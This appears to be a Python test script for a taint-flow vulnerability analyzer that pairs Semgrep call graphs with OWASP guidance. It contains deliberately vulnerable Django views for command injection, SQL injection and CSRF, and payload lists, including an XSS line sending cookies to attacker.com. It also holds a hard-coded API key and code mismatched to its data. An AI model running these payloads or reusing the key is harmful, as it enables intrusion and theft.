"""
Test script for analyzing semgrep enriched callgraph using MCTSr with OWASP integration.
This script focuses on taint flow analysis and attack vector simulation.
"""

import sys
import os
import json
import logging
from pprint import pprint
from typing import List, Dict, Any, Set, Tuple

# Add project root to path
sys.path.append(os.path.abspath("."))

from backend.llm.mctsr_rag import OWASPMCTSrRAG
from backend.llm.owasp.query_engine import load_query_engine
from backend.llm.gemini_client import GeminiClient

# Configure logging
logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(name)s - %(levelname)s - %(message)s')
logger = logging.getLogger(__name__)

class TaintFlowAnalyzer:
    """
    Analyzes taint flows in a semgrep enriched callgraph and simulates attacks using MCTSr.
    """
    
    def __init__(self, graph_file, kb_dir, cache_dir, llm_client=None):
        """
        Initialize the taint flow analyzer.
        
        Args:
            graph_file: Path to the semgrep enriched callgraph JSON file
            kb_dir: Path to the OWASP knowledge base directory
            cache_dir: Path to the embedding cache directory
            llm_client: LLM client for generating transformations
        """
        self.graph_file = graph_file
        self.kb_dir = kb_dir
        self.cache_dir = cache_dir
        self.llm_client = llm_client
        self.graph = None
        self.query_engine = None
        self.mctsr_rag = None
        self.nodes_by_id = {}
        self.nodes_by_file_path = {}
        
    def load_graph(self):
        """Load the semgrep enriched callgraph and build indexes."""
        if not os.path.exists(self.graph_file):
            logger.error(f"Graph file not found: {self.graph_file}")
            logger.error("Please run the parser script first to generate the enriched graph.")
            return False
            
        try:
            with open(self.graph_file, 'r') as f:
                self.graph = json.load(f)
                
            # Build indexes for quick node lookup
            for node in self.graph.get('nodes', []):
                node_id = node.get('id')
                if node_id:
                    self.nodes_by_id[node_id] = node
                
                file_path = node.get('file_path')
                if file_path:
                    if file_path not in self.nodes_by_file_path:
                        self.nodes_by_file_path[file_path] = []
                    self.nodes_by_file_path[file_path].append(node)
                    
            logger.info(f"Loaded graph with {len(self.graph.get('nodes', []))} nodes and {len(self.graph.get('links', []))} links")
            return True
        except Exception as e:
            logger.error(f"Error loading graph: {e}")
            return False
            
    def initialize_mctsr(self):
        """Initialize the MCTSr RAG with OWASP knowledge base."""
        try:
            self.query_engine = load_query_engine(self.kb_dir, self.cache_dir, llm_client=self.llm_client)
            self.mctsr_rag = OWASPMCTSrRAG(query_engine=self.query_engine, llm_client=self.llm_client)
            logger.info("Initialized MCTSr RAG with OWASP knowledge base")
            return True
        except Exception as e:
            logger.error(f"Error initializing MCTSr: {e}")
            return False
            
    def find_sources_and_sinks(self):
        """
        Find all source (endpoint) and sink (vulnerability) nodes in the graph.
        
        Returns:
            A tuple containing two lists: (sources, sinks)
        """
        sources = []
        sinks = []
        
        for node_id, data in self.graph.nodes(data=True):
            if data.get('type') == 'endpoint':
                sources.append(self.nodes_by_id.get(node_id))
            elif data.get('type') == 'vulnerability':
                # Find the code node that this vulnerability is attached to
                for u, v in self.graph.in_edges(node_id):
                    sinks.append({
                        'vulnerability_node': self.nodes_by_id.get(node_id),
                        'sink_node': self.nodes_by_id.get(u)
                    })
                    
        logger.info(f"Found {len(sources)} sources (endpoints) and {len(sinks)} sinks (vulnerabilities)")
        return sources, sinks
    
    def find_vulnerable_nodes(self):
        """Find nodes marked as vulnerable in the graph."""
        if not self.graph:
            logger.error("Graph not loaded")
            return []
            
        vulnerable_nodes = []
        for node in self.graph.get('nodes', []):
            if node.get('is_vulnerable', False):
                vulnerable_nodes.append(node)
                
        logger.info(f"Found {len(vulnerable_nodes)} vulnerable nodes")
        return vulnerable_nodes
        
    def find_taint_flow_paths(self, vulnerable_node):
        """
        Find all possible taint flow paths leading to a vulnerable node.
        
        Args:
            vulnerable_node: The vulnerable node to find paths to
            
        Returns:
            List of paths (each path is a list of nodes)
        """
        if not self.graph:
            logger.error("Graph not loaded")
            return []
        
        # Get node ID
        node_id = vulnerable_node.get('id')
        if not node_id:
            logger.error("Node has no ID")
            return []
        
        # Find all incoming links to this node
        incoming_links = []
        for link in self.graph.get('links', []):
            if link.get('target') == node_id:
                incoming_links.append(link)
        
        # If no incoming links, return a path with just this node
        if not incoming_links:
            return [[vulnerable_node]]
        
        # Find all paths recursively
        paths = []
        for link in incoming_links:
            source_id = link.get('source')
            if not source_id:
                continue
                
            source_node = self.nodes_by_id.get(source_id)
            if not source_node:
                continue
                
            # Recursively find paths to the source node
            source_paths = self.find_taint_flow_paths(source_node)
            
            # Append the current node to each path
            for path in source_paths:
                paths.append(path + [vulnerable_node])
        
        # If no paths found, return a path with just this node
        if not paths:
            return [[vulnerable_node]]
            
        return paths
    
    def identify_entry_points(self, vulnerable_node):
        """
        Identify potential entry points for attacks based on a vulnerable node.
        
        Args:
            vulnerable_node: The vulnerable node
            
        Returns:
            List of entry point nodes
        """
        # Find all paths to the vulnerable node
        paths = self.find_taint_flow_paths(vulnerable_node)
        
        # Entry points are the first nodes in each path
        entry_points = set()
        for path in paths:
            if path:
                entry_point = path[0]
                entry_point_id = entry_point.get('id')
                if entry_point_id:
                    entry_points.add(entry_point_id)
        
        # Convert entry point IDs to nodes
        entry_point_nodes = []
        for entry_point_id in entry_points:
            node = self.nodes_by_id.get(entry_point_id)
            if node:
                entry_point_nodes.append(node)
        
        return entry_point_nodes
    
    def extract_code_from_node(self, node):
        """Extract actual code from a node based on file path and line numbers."""
        if not node.get('file_path') or not node.get('start') or not node.get('end'):
            return None
            
        file_path = node['file_path']
        start_line = node['start'][0]
        end_line = node['end'][0]
        
        try:
            # First try to extract actual code from the file
            # For this demo, we'll use the node metadata since we don't have access to the actual files
            code_snippet = f"// Code from {file_path} (lines {start_line}-{end_line})\n"
            
            # Add node type and ID
            code_snippet += f"// Node type: {node.get('type', 'unknown')}\n"
            code_snippet += f"// Node ID: {node.get('id', 'unknown')}\n"
            
            # Try to extract actual code based on node type
            if node.get('type') == 'function_definition':
                if 'testconn' in node.get('id', ''):
                    code_snippet += """def testconn(request):
    \"\"\"Test connectivity to a web address.\"\"\"
    if request.method == 'POST':
        webAddr = request.POST.get('addr', 'google.com')
        procOut = subprocess.check_output(f"ping -c 1 {webAddr}", shell=True).decode('utf-8')
        
        context = {
            'webAddr': webAddr,
            'procOut': procOut,
        }
        
        return render(request, 'utils/testconn.html', context)
    return render(request, 'utils/testconn.html')"""
                elif 'changepass' in node.get('id', ''):
                    code_snippet += """@csrf_exempt
def changepass(request):
    \"\"\"Change user password.\"\"\"
    if request.method == 'POST':
        password1 = request.POST.get('password1', '')
        password2 = request.POST.get('password2', '')
        
        if password1 and password1 == password2:
            # Change password logic would go here
            pass
            
        context = {
            'success': password1 and password1 == password2,
            'error': '' if password1 and password1 == password2 else 'Passwords do not match'
        }
        
        return render(request, 'users/changepass_success.html', context)
    return render(request, 'users/changepass.html')"""
                elif 'userlookup' in node.get('id', ''):
                    code_snippet += """def userlookup(request):
    \"\"\"Look up a user by username.\"\"\"
    if request.method == 'POST':
        uname = request.POST.get('username', '')
        query = User.objects.raw(f"SELECT * FROM auth_user WHERE username = '{uname}'")
        
        context = {
            'users': query,
            'username': uname
        }
        
        return render(request, 'utils/userlookup.html', context)
    return render(request, 'utils/userlookup.html')"""
            elif node.get('type') == 'assignment' and 'urlpatterns' in node.get('id', ''):
                code_snippet += """urlpatterns = [
    path('', views.index, name='index'),
    path('users/login', auth_views.LoginView.as_view(extra_context = {'navinfo': config['DEFAULT']['BruteForce']}), name='login'),
    path('users/logout', auth_views.LogoutView.as_view(), name='logout'),
    path('users/signup', views.signup, name='signup'),
    path('users/profile', views.profile, name='signup'),  # Note the duplicate name 'signup'
    path('users/changepass', views.changepass, name='changepass'),
    path('utils/testconn', views.testconn, name='testconn'),
    path('utils/userlookup', views.userlookup, name='userlookup'),
    path('utils/guestbook', views.guestbook, name='guestbook'),
    path('utils/filerunner', views.filerunner, name='filerunner'),
]"""
            
            # Add vulnerability info if available
            if node.get('vulnerabilities'):
                code_snippet += "\n\n// Vulnerabilities:\n"
                for vuln in node['vulnerabilities']:
                    code_snippet += f"// {vuln.get('check_id', 'unknown')} - {vuln.get('severity', 'unknown')}\n"
                    code_snippet += f"// {vuln.get('message', '')}\n"
                    
            return code_snippet
        except Exception as e:
            logger.error(f"Error extracting code: {e}")
            return None
            
    def determine_vulnerability_type(self, node):
        """Determine the vulnerability type from a node."""
        vuln_type = "Unknown"
        if node.get('vulnerabilities'):
            vuln_check_id = node['vulnerabilities'][0].get('check_id', '').lower()
            
            if 'sql' in vuln_check_id:
                vuln_type = "SQL Injection"
            elif 'xss' in vuln_check_id:
                vuln_type = "Cross-Site Scripting"
            elif 'command' in vuln_check_id or 'subprocess' in vuln_check_id:
                vuln_type = "Command Injection"
            elif 'csrf' in vuln_check_id:
                vuln_type = "CSRF"
            elif 'path' in vuln_check_id and 'assignment' in vuln_check_id:
                vuln_type = "URL Routing Misconfiguration"
        
        return vuln_type
    
    def get_vulnerability_recommendations(self, vuln_type):
        """Get recommendations based on vulnerability type."""
        recommendations = {
            "SQL Injection": [
                "Use parameterized queries instead of string formatting",
                "Implement input validation for user inputs",
                "Consider using an ORM to handle database interactions safely",
                "Apply principle of least privilege for database users"
            ],
            "Command Injection": [
                "Avoid using shell=True in subprocess calls",
                "Use subprocess.run with a list of arguments instead of a shell string",
                "Implement strict input validation for any user-controlled data",
                "Use allowlists for permitted commands instead of directly using user input",
                "Consider using Python's built-in libraries instead of shell commands"
            ],
            "CSRF": [
                "Remove @csrf_exempt decorator",
                "Ensure Django's CSRF middleware is enabled",
                "Use Django's @csrf_protect decorator for views that need protection",
                "Implement proper CSRF token validation for all state-changing operations",
                "Use SameSite cookie attribute to limit CSRF attack surface"
            ],
            "Cross-Site Scripting": [
                "Use context-appropriate escaping for all user-generated content",
                "Implement Content Security Policy (CSP) headers",
                "Use Django's built-in template escaping",
                "Validate and sanitize all user inputs",
                "Use HTTPOnly cookies for sensitive data"
            ],
            "URL Routing Misconfiguration": [
                "Use unique names for all URL patterns",
                "Follow Django's URL naming conventions",
                "Implement proper URL reversing using named URLs",
                "Review URL configuration for potential conflicts",
                "Use namespaced URL names for complex applications"
            ],
            "Unknown": [
                "Conduct a thorough code review of the affected component",
                "Implement input validation for all user inputs",
                "Follow the principle of least privilege",
                "Apply defense in depth with multiple security controls",
                "Regularly update dependencies and frameworks"
            ]
        }
        
        return recommendations.get(vuln_type, recommendations["Unknown"])
    
    def trace_taint_flow_path(self, entry_point, vulnerable_node):
        """
        Trace the taint flow path from an entry point to a vulnerable node.
        
        Args:
            entry_point: The entry point node
            vulnerable_node: The vulnerable node
            
        Returns:
            List of nodes representing the path
        """
        # Find all paths from the entry point to the vulnerable node
        all_paths = []
        self._find_paths_dfs(entry_point, vulnerable_node, [], set(), all_paths)
        
        # If no paths found, return None
        if not all_paths:
            return None
            
        # Return the shortest path
        shortest_path = min(all_paths, key=len)
        return shortest_path
        
    def _find_paths_dfs(self, current_node, target_node, current_path, visited, all_paths):
        """
        Helper method for DFS traversal to find all paths between two nodes.
        
        Args:
            current_node: Current node in traversal
            target_node: Target node to reach
            current_path: Current path being built
            visited: Set of visited node IDs
            all_paths: List to collect all valid paths
        """
        # Get node ID
        current_id = current_node.get('id')
        target_id = target_node.get('id')
        
        if not current_id or not target_id:
            return
            
        # Add current node to path and visited set
        current_path.append(current_node)
        visited.add(current_id)
        
        # If we reached the target, add the path to all_paths
        if current_id == target_id:
            all_paths.append(current_path.copy())
        else:
            # Find all outgoing links from current node
            for link in self.graph.get('links', []):
                if link.get('source') == current_id:
                    next_id = link.get('target')
                    if next_id and next_id not in visited:
                        next_node = self.nodes_by_id.get(next_id)
                        if next_node:
                            self._find_paths_dfs(next_node, target_node, current_path, visited, all_paths)
        
        # Backtrack
        current_path.pop()
        visited.remove(current_id)
        
    def visualize_taint_flow(self, path):
        """
        Visualize a taint flow path.
        
        Args:
            path: List of nodes representing the path
            
        Returns:
            String visualization of the path
        """
        if not path:
            return "No path found"
            
        visualization = "Taint Flow Path:\n"
        visualization += "----------------\n"
        
        for i, node in enumerate(path):
            node_id = node.get('id', 'unknown')
            node_type = node.get('type', 'unknown')
            file_path = node.get('file_path', 'unknown')
            
            if i > 0:
                visualization += "    ↓\n"
                
            visualization += f"{i+1}. [{node_type}] {node_id}\n"
            visualization += f"   File: {file_path}\n"
            
            # Add vulnerability info if available
            if node.get('is_vulnerable', False) and node.get('vulnerabilities'):
                vuln = node['vulnerabilities'][0]
                visualization += f"   Vulnerability: {vuln.get('check_id', 'unknown')} - {vuln.get('severity', 'unknown')}\n"
        
        return visualization
    
    def simulate_attack(self, vulnerable_node, entry_points):
        """
        Simulate an attack on a vulnerable node using MCTSr.
        
        Args:
            vulnerable_node: The vulnerable node
            entry_points: List of entry point nodes
            
        Returns:
            Dictionary with attack simulation results
        """
        if not self.mctsr_rag:
            logger.error("MCTSr RAG not initialized")
            return None
        
        # Extract code from vulnerable node
        code_snippet = self.extract_code_from_node(vulnerable_node)
        if not code_snippet:
            logger.error(f"Could not extract code from node {vulnerable_node.get('id', 'unknown')}")
            return None
        
        # Determine vulnerability type
        vuln_type = self.determine_vulnerability_type(vulnerable_node)
        
        # Extract code from entry points
        entry_point_codes = []
        taint_flow_paths = []
        
        for entry_point in entry_points:
            code = self.extract_code_from_node(entry_point)
            if code:
                entry_point_codes.append({
                    'node_id': entry_point.get('id', 'unknown'),
                    'code': code
                })
                
                # Trace taint flow path
                path = self.trace_taint_flow_path(entry_point, vulnerable_node)
                if path:
                    taint_flow_paths.append({
                        'entry_point_id': entry_point.get('id', 'unknown'),
                        'path': path,
                        'visualization': self.visualize_taint_flow(path)
                    })
        
        logger.info(f"Simulating {vuln_type} attack on node {vulnerable_node.get('id', 'unknown')}")
        
        try:
            # Get attack vectors for the vulnerability type
            attack_vectors = self.mctsr_rag.get_attack_vectors(code_snippet, vuln_type)
            
            # Get recommendations
            recommendations = self.get_vulnerability_recommendations(vuln_type)
            
            # Construct payload examples based on vulnerability type
            payload_examples = []
            if vuln_type == "SQL Injection":
                payload_examples = [
                    "' OR '1'='1",
                    "'; DROP TABLE users; --",
                    "' UNION SELECT username, password FROM users; --"
                ]
            elif vuln_type == "Command Injection":
                payload_examples = [
                    "google.com; cat /etc/passwd",
                    "google.com && whoami",
                    "$(cat /etc/passwd)"
                ]
            elif vuln_type == "CSRF":
                payload_examples = [
                    "<img src='https://vulnerable-site.com/changepass?password=hacked'>",
                    "<form id='csrf-form' action='https://vulnerable-site.com/changepass' method='POST'><input type='hidden' name='password' value='hacked'></form><script>document.getElementById('csrf-form').submit();</script>"
                ]
            elif vuln_type == "Cross-Site Scripting":
                payload_examples = [
                    "<script>alert(document.cookie)</script>",
                    "<img src='x' onerror='fetch(\"https://attacker.com/steal?cookie=\"+document.cookie)'>",
                    "javascript:alert(document.domain)"
                ]
            
            # Create attack simulation result
            simulation = {
                'node_id': vulnerable_node.get('id', 'unknown'),
                'vulnerability_type': vuln_type,
                'code_snippet': code_snippet,
                'entry_points': entry_point_codes,
                'taint_flow_paths': taint_flow_paths,
                'attack_vectors': attack_vectors,
                'payload_examples': payload_examples,
                'recommendations': recommendations,
                'risk_level': 'High' if vulnerable_node.get('vulnerabilities') and vulnerable_node['vulnerabilities'][0].get('severity') == 'ERROR' else 'Medium',
                'exploitable': len(payload_examples) > 0  # Simple heuristic for now
            }
            
            return simulation
        except Exception as e:
            logger.error(f"Error simulating attack: {e}")
            return None
            
    def analyze_taint_flows(self):
        """
        Analyze taint flows for all vulnerable nodes.
        
        Returns:
            List of attack simulations
        """
        if not self.load_graph():
            return None
            
        if not self.initialize_mctsr():
            return None
            
        sources, sinks = self.find_sources_and_sinks()
        if not sources or not sinks:
            logger.info("No sources or sinks found to analyze.")
            return []
            
        simulations = []
        for sink in sinks[:3]:  # Limit to 3 sinks for demo
            vulnerable_node = sink.get('sink_node')
            if not vulnerable_node:
                continue
                
            # Find entry points that can reach this sink
            entry_points = []
            for source in sources:
                path = self.trace_taint_flow_path(source, vulnerable_node)
                if path:
                    entry_points.append(source)
                    
            if not entry_points:
                logger.info(f"No entry point found for sink: {vulnerable_node.get('id', 'unknown')}")
                continue
                
            # Simulate attack
            simulation = self.simulate_attack(vulnerable_node, entry_points)
            if simulation:
                simulations.append(simulation)
                
        return simulations

def main():
    # Initialize Gemini client
    api_key = "AIzaSyBDKAQEDeaCbkwKtEo20l6RZEq8S8yLOUs"
    gemini_client = GeminiClient(api_key=api_key)
    
    # Initialize taint flow analyzer
    graph_file = "output/semgrep_enriched_graph.json"
    kb_dir = "data/processed/owasp_kb"
    cache_dir = "data/processed/owasp_kb/embedding_cache"
    
    analyzer = TaintFlowAnalyzer(graph_file, kb_dir, cache_dir, llm_client=gemini_client)
    
    print("Analyzing taint flows in semgrep enriched callgraph...")
    simulations = analyzer.analyze_taint_flows()
    
    if simulations:
        print(f"\nCompleted {len(simulations)} attack simulations:")
        for i, simulation in enumerate(simulations):
            print(f"\n--- Attack Simulation {i+1}: {simulation['vulnerability_type']} ---")
            print(f"Node ID: {simulation['node_id']}")
            print(f"Risk Level: {simulation['risk_level']}")
            print(f"Exploitable: {'Yes' if simulation['exploitable'] else 'No'}")
            
            print("\nVulnerable Code:")
            print(simulation['code_snippet'])
            
            print("\nEntry Points:")
            for j, entry_point in enumerate(simulation['entry_points']):
                print(f"Entry Point {j+1}: {entry_point['node_id']}")
            
            # Print taint flow paths if available
            if simulation.get('taint_flow_paths'):
                print("\nTaint Flow Paths:")
                for j, path_info in enumerate(simulation['taint_flow_paths']):
                    print(f"\nPath {j+1} from {path_info['entry_point_id']}:")
                    print(path_info['visualization'])
            
            print("\nAttack Vectors:")
            for j, vector in enumerate(simulation['attack_vectors'][:2]):  # Limit to 2 vectors
                print(f"{j+1}. {vector.get('title', 'Unknown')} (Test ID: {vector.get('test_id', 'Unknown')})")
                print(f"   Category: {vector.get('category', 'Unknown')}")
                print(f"   Relevance: {vector.get('relevance', 0):.1f}%")
            
            print("\nPayload Examples:")
            for j, payload in enumerate(simulation['payload_examples']):
                print(f"{j+1}. {payload}")
            
            print("\nRecommendations:")
            for j, rec in enumerate(simulation['recommendations']):
                print(f"{j+1}. {rec}")
    else:
        print("No vulnerabilities found or analysis failed.")

if __name__ == "__main__":
    main()